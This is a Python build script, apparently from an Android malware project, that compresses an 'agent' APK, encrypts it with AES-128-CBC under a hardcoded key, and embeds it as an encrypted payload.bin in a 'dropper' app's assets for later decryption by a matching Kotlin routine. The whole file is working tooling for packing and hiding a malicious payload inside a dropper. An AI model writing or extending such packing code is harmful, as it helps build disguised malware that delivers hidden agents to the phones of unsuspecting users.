#!/usr/bin/env python3
"""R9: encrypt the agent APK into dropper/src/main/assets/payload.bin.

Layout: 25-byte header | 16-byte IV | AES-128-CBC(gzip(apk)).
Key must match dropper PayloadDecrypt.kt."""
import gzip
import os
import sys

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = b"nova2dropper2026"


def main():
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    apk = sys.argv[1] if len(sys.argv) > 1 else os.path.join(
        root, "agent/app/build/outputs/apk/release/app-release.apk"
    )
    out = sys.argv[2] if len(sys.argv) > 2 else os.path.join(
        root, "agent/dropper/src/main/assets/payload.bin"
    )
    data = gzip.compress(open(apk, "rb").read(), 9)
    iv = os.urandom(16)
    pad = 16 - (len(data) % 16)
    data += bytes([pad]) * pad
    enc = Cipher(algorithms.AES(KEY), modes.CBC(iv)).encryptor()
    ct = enc.update(data) + enc.finalize()
    header = b"NOVA2DROPPER" + b"\x00" * 13  # 25 bytes
    os.makedirs(os.path.dirname(out), exist_ok=True)
    open(out, "wb").write(header + iv + ct)
    print("wrote", out, len(header) + 16 + len(ct), "bytes")


if __name__ == "__main__":
    main()
